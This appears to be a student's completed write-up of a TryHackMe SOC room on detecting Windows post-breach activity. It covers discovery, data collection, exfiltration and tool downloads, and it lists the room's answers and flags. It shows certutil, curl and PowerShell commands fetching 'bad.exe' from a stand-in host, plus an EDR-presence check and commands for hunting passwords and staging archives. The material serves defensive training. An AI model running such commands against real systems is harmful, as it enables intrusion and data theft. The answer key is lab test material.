<!-- viz:banner -->
<p align="center">
  <img src="../../../../../assets/banners/tryhackme-modules-soc-level-1-09-windows-security-monitoring-03-windows-threat-detection-2.svg" alt="Windows Threat Detection 2 banner" width="100%">
</p>
<!-- /viz:banner -->

# TryHackMe Room: Windows Threat Detection 2

**Path:** SOC Level 1  
**Module Type:** Concept + Practical (Discovery and Collection)  
**Difficulty:** Intermediate  
**Status:** Completed  

<!-- viz:icons -->
<p align="center">
  <a href="https://tryhackme.com/room/windowsthreatdetection2"><img src="https://cdn-images.tryhackme.com/room-icons/678ecc92c80aa206339f0f23-1749505713793" width="110" alt="Windows Threat Detection 2 room icon"></a>
</p>
<p align="center">
  <a href="https://tryhackme.com/room/windowsthreatdetection2"><img src="https://img.shields.io/badge/TryHackMe-Open%20room-c11111?style=for-the-badge" alt="TryHackMe: Open room"></a>
  <img src="https://img.shields.io/badge/Difficulty-Medium-d97706?style=for-the-badge" alt="Difficulty: Medium">
</p>
<!-- /viz:icons -->

---

# Summary

This room follows what happens **after the breach**: discovery, collection, exfiltration and downloading more tools.

It covers:

- Discovery commands and GUI discovery
- Process trees
- Collection targets and data stealers
- Exfiltration destinations
- Ingress tool transfer

> A burst of "harmless" commands is the attacker **looking around**

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | Room goals | ✔ |
| 2 | Discovery Overview | Commands | ✔ |
| 3 | Detecting Discovery | Process tree | ✔ |
| 4 | Collection Overview | Targets | ✔ |
| 5 | Detecting Collection | Stealers | ✔ |
| 6 | Ingress Tool Transfer | Downloads | ✔ |
| 7 | Conclusion | Recap | ✔ |

---

# Key Concepts Covered

- Discovery, Collection, Credential Access and Exfiltration
- Correlating `ProcessId` and `ParentProcessId`
- Living off built-in tools

---

<!-- viz:diagram -->
# At a Glance

```mermaid
flowchart LR
    n0("Discovery")
    n1("Credential access")
    n2("Collection")
    n3("Exfiltration")
    n0 --> n1
    n1 --> n2
    n2 --> n3
    classDef c0 fill:#8250df,stroke:#4c2889,stroke-width:2px,color:#ffffff
    classDef c1 fill:#1f6feb,stroke:#0b3d91,stroke-width:2px,color:#ffffff
    classDef c2 fill:#0e8a8a,stroke:#075e5e,stroke-width:2px,color:#ffffff
    classDef c3 fill:#2ea44f,stroke:#165c2b,stroke-width:2px,color:#ffffff
    classDef c4 fill:#bf8700,stroke:#7d5800,stroke-width:2px,color:#ffffff
    classDef c5 fill:#d1242f,stroke:#82071e,stroke-width:2px,color:#ffffff
    class n0 c0
    class n1 c2
    class n2 c3
    class n3 c5
```

```mermaid
%%{init: {"theme": "base", "themeVariables": {"git0": "#111827", "gitBranchLabel0": "#ffffff", "cScale0": "#6d28d9", "cScaleLabel0": "#ffffff", "cScaleInv0": "#6d28d9", "cScale1": "#1d4ed8", "cScaleLabel1": "#ffffff", "cScaleInv1": "#1d4ed8", "cScale2": "#0f766e", "cScaleLabel2": "#ffffff", "cScaleInv2": "#0f766e", "cScale3": "#15803d", "cScaleLabel3": "#ffffff", "cScaleInv3": "#15803d", "cScale4": "#a16207", "cScaleLabel4": "#ffffff", "cScaleInv4": "#a16207", "cScale5": "#c2410c", "cScaleLabel5": "#ffffff", "cScaleInv5": "#c2410c", "cScale6": "#b91c1c", "cScaleLabel6": "#ffffff", "cScaleInv6": "#b91c1c", "cScale7": "#be185d", "cScaleLabel7": "#ffffff", "cScaleInv7": "#be185d", "cScale8": "#7e22ce", "cScaleLabel8": "#ffffff", "cScaleInv8": "#7e22ce", "cScale9": "#4338ca", "cScaleLabel9": "#ffffff", "cScaleInv9": "#4338ca", "cScale10": "#0369a1", "cScaleLabel10": "#ffffff", "cScaleInv10": "#0369a1", "cScale11": "#4d7c0f", "cScaleLabel11": "#ffffff", "cScaleInv11": "#4d7c0f"}}}%%
mindmap
  root((Windows Threat Detection 2))
    Introduction
      Room goals
    Discovery Overview
      Commands
    Detecting Discovery
      Process tree
    Collection Overview
      Targets
    Detecting Collection
      Stealers
    Ingress Tool Transfer
      Downloads
    Conclusion
      Recap
```

---
<!-- /viz:diagram -->

# Room Notes & Task Breakdown

---

## Task 2: Discovery Overview

**Room Objective:**  
Know the commands attackers run first.

---

### Key Learning

- Attackers ask who, where and what is protecting this host
- Commands cover files, users, system, network and antivirus
- GUI tools can be used for the same aim

---

| Looking for | Commands |
|------------|----------|
| Files | `type`, `dir`, `Get-Content`, `Get-ChildItem` |
| Users | `whoami`, `net user`, `net localgroup`, `query user` |
| System and apps | `systeminfo`, `tasklist /v`, `Get-Service` |
| Network | `ipconfig /all`, `netstat -ano` |
| Antivirus | `Get-WmiObject -Namespace "root\SecurityCenter2" -Query "SELECT * FROM AntivirusProduct"` |

---

These commands are built into Windows, which is why attackers use them and why one on its own proves little.

---

### Q1: Open CMD and type "net user Administrator". Which privileged group does the user belong to?

`Administrators`

> [!NOTE]
> **Explanation:**  
> Listed under the local group memberships.

---

### Q2: What is the "Image" field of the net command you just run?

`C:\Windows\System32\net.exe`

> [!NOTE]
> **Explanation:**  
> From the Sysmon process creation event.

---

### Insight

> [!TIP]
> `whoami` is a small command with a loud meaning

---

### Common Struggles

> [!WARNING]
> - Alerting on any single recon command

---

## Task 3: Detecting Discovery

**Room Objective:**  
Find where discovery commands come from.

---

### Key Learning

- Look for clusters and trace the parent
- Use Sysmon event 1 or PowerShell history
- Several commands close together matter

---

```text
invoice.pdf.exe
├── cmd.exe        ipconfig, whoami /priv, net user, tasklist /v
└── powershell.exe Get-Service, Get-MpPreference
```

An attacker with a desktop session may use GUI tools instead, which appear as `explorer.exe` starting things like `mmc.exe` or `taskmgr.exe`.

IT staff and legitimate software run these commands too. Several in a short window, from an unusual parent, is the signal.

---

A process tree answers where the commands came from. A document or downloaded program as the grandparent changes routine commands into an incident.

---

### Q1: What is the first command the invoice.pdf.exe executes?

`whoami`

> [!NOTE]
> **Explanation:**  
> The first child process in time order.

---

### Q2: Which command did the malware use to check the presence of MS Defender EDR?

`cmd /c "tasklist /v | findstr MsSense.exe || echo No MS Defender EDR"`

> [!NOTE]
> **Explanation:**  
`MsSense.exe` is the Defender for Endpoint process.

---

### Q3: To which domain did the malware send the discovered data?

`exfil.beecz.cafe`

> [!NOTE]
> **Explanation:**  
> Seen in the network or DNS events of the process.

---

### Insight

> [!TIP]
> Same command, different parent, different verdict

---

### Common Struggles

> [!WARNING]
> - Ignoring GUI based discovery

---

## Task 4: Collection Overview

**Room Objective:**  
See what is worth stealing on a host.

---

### Key Learning

- Targets: documents, keys, wallets, browser data
- Browser data and SSH keys are valuable
- Collection is followed by exfiltration

---

| Goal | Examples |
|-----|----------|
| Blackmail | Chat data, photos, browser history |
| Money | Banking cookies, crypto wallets |
| Corporate access | `.ssh` keys, database files |

Stolen data leaves through cloud storage, code repositories, messaging services or domains built to look trustworthy.

---

What is collected depends on the goal: money, blackmail or access to the company. Exfiltration then often uses services that look ordinary.

---

### Q1: What is the Facebook password that the user saved in Chrome?

`nsAghv51BBav90!`

> [!NOTE]
> **Explanation:**  
> Lab account, visible in Chrome's password manager.

---

### Q2: Which interesting SSH key does the user store on disk?

`thm-access-database.key`

> [!NOTE]
> **Explanation:**  
> Found by searching the user's profile.

---

### Q3: What is the secret PDF file explaining TryHackMe's internal network?

`thm-network-diagram-2025.pdf`

> [!NOTE]
> **Explanation:**  
> Found in the user's document folders.

---

### Insight

> [!TIP]
> Saved passwords and SSH keys turn one host into many

---

### Common Struggles

> [!WARNING]
> - Thinking only files on the Desktop matter

---

## Task 5: Detecting Collection

**Room Objective:**  
Catch manual collection and a data stealer.

---

### Key Learning

- Manual collection uses normal programs, stealers use their own code
- Watch for archives and staging folders
- Network and DNS events show the destination

---

| Command | Meaning |
|--------|---------|
| `notepad.exe ...finances-2025.csv` | Reading a sensitive file |
| `type debug-logs.txt \| findstr password` | Searching for passwords |
| `Get-ChildItem -Recurse -Filter *.pdf` | Hunting file types |
| `Compress-Archive` or `7za.exe a` | Staging before exfiltration |

A **data stealer** does this with its own code, so there may be few commands to read and it is harder to know exactly what was taken.

---

With a human, I can often see each file opened and archived. With a stealer, the staging folder, the network connection and any clipboard or file access are what remain.

---

### Q1: What directory does the stealer create?

`staging_58f1`

> [!NOTE]
> **Explanation:**  
> Where collected files are gathered.

---

### Q2: Which three file extensions does the malware search for?

`docx, pdf, xlsx`

> [!NOTE]
> **Explanation:**  
> Common document types.

---

### Q3: Which PowerShell cmdlet does the malware use to get clipboard content?

`Get-ClipBoard`

> [!NOTE]
> **Explanation:**  
> Clipboards often hold copied passwords.

---

### Q4: Which domain does the malware exfiltrate the data to?

`collecteddata-storage-2025.s3.amazonaws.com`

> [!NOTE]
> **Explanation:**  
> A trusted cloud provider hosting the attacker's bucket.

---

### Insight

> [!TIP]
> An archive created in a temp folder is a warning

---

### Common Struggles

> [!WARNING]
> - Expecting command lines from every stealer

---

## Task 6: Ingress Tool Transfer

**Room Objective:**  
Recognise common ways of downloading tools.

---

### Key Learning

- certutil, curl, PowerShell, browser
- The process making the connection matters
- Legitimate sites can host tools

---

```powershell
certutil.exe -urlcache -f https://example.thm/bad.exe good.exe
curl.exe https://example.thm/bad.exe -o good.exe
powershell -c "Invoke-WebRequest -Uri 'https://example.thm/bad.exe' -OutFile 'good.exe'"
```

A browser or RDP copy and paste works as well. Check which process connected, to which domain, and what file appeared.

I downloaded the same lab URL (`http://appsforfree.thm/trojan.exe`) four ways.

---

### Q1: Navigate to the URL in Chrome. What is the flag in the response?

`THM{just_use_web_browser}`

> [!NOTE]
> **Explanation:**  
> Browser download.

---

### Q2: Download the file using curl.exe. What is the flag in the response?

`THM{curl_is_cool}`

> [!NOTE]
> **Explanation:**  
> curl is included in recent Windows.

---

### Q3: Now use certutil.exe. What is the flag in the response?

`THM{abusing_certutil}`

> [!NOTE]
> **Explanation:**  
> A certificate tool misused as a downloader.

---

### Q4: Download the same file using PowerShell IWR. What is the flag in the response?

`THM{power_of_powershell}`

> [!NOTE]
> **Explanation:**  
`Invoke-WebRequest`.

---

### Insight

> [!TIP]
> A trusted domain such as a cloud bucket does not make the transfer trusted

---

### Common Struggles

> [!WARNING]
> - Raising an alarm on a single `ipconfig`
> - Losing the process tree after the second level
> - Watching only PowerShell for downloads

---

# Tools / Technologies Introduced

- Sysmon
- certutil, curl, PowerShell
- 7-Zip

---

# Post-Breach Detection Cheat Sheet

| Stage | Signal |
|------|--------|
| Discovery | Cluster of recon commands, one parent |
| Collection | Sensitive files opened, archive created |
| Exfiltration | Upload to cloud or odd domain |
| Tool transfer | certutil, curl or IWR fetching an executable |

---

# Reflection

None of these commands is malicious on its own. The parent process and the timing are what made them suspicious.

> **Discover → Collect → Archive → Exfiltrate**

### From a SOC / DFIR POV

> [!IMPORTANT]
> - Assume saved browser passwords and SSH keys are exposed after a stealer, and rotate them
> - Keep the staging folder as evidence of what was gathered
> - Use proxy logs to estimate how much data left
